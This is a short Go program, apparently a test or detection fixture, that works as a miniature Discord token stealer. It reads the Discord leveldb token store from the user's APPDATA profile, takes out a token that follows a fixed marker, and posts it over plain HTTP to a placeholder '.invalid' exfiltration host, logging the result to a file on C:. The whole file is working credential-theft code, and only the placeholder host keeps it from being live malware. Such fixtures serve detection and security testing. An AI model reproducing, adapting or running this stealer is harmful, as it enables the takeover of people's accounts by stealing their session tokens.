// gx_stealer: a token stealer in miniature, in Go. It reads the Discord token store from the
// user's profile, takes the token out and posts it over plain HTTP to a reserved (.invalid) host.
// Expected: the Discord marker is reported read and sent.
package main

import (
	"bytes"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"time"
)

func main() {
	p := filepath.Join(os.Getenv("APPDATA"), "discord", "Local Storage", "leveldb", "000005.ldb")
	data, err := os.ReadFile(p)
	token := ""
	if err == nil {
		if i := bytes.Index(data, []byte("dQw4w9WgXcQ:")); i >= 0 {
			rest := data[i+12:]
			if j := bytes.IndexByte(rest, '"'); j >= 0 {
				token = string(rest[:j])
			}
		}
	}
	result := "no token"
	if token != "" {
		client := &http.Client{Timeout: 20 * time.Second}
		resp, err := client.Post("http://exfil.wainemu.invalid/upload", "application/x-www-form-urlencoded",
			bytes.NewBufferString("token="+token))
		if err != nil {
			result = "post failed"
		} else {
			resp.Body.Close()
			result = fmt.Sprintf("sent status=%d", resp.StatusCode)
		}
	}
	msg := "gx-stealer: " + result
	os.WriteFile(`C:\result_gostealer.txt`, []byte(msg), 0o644)
	fmt.Println(msg)
}
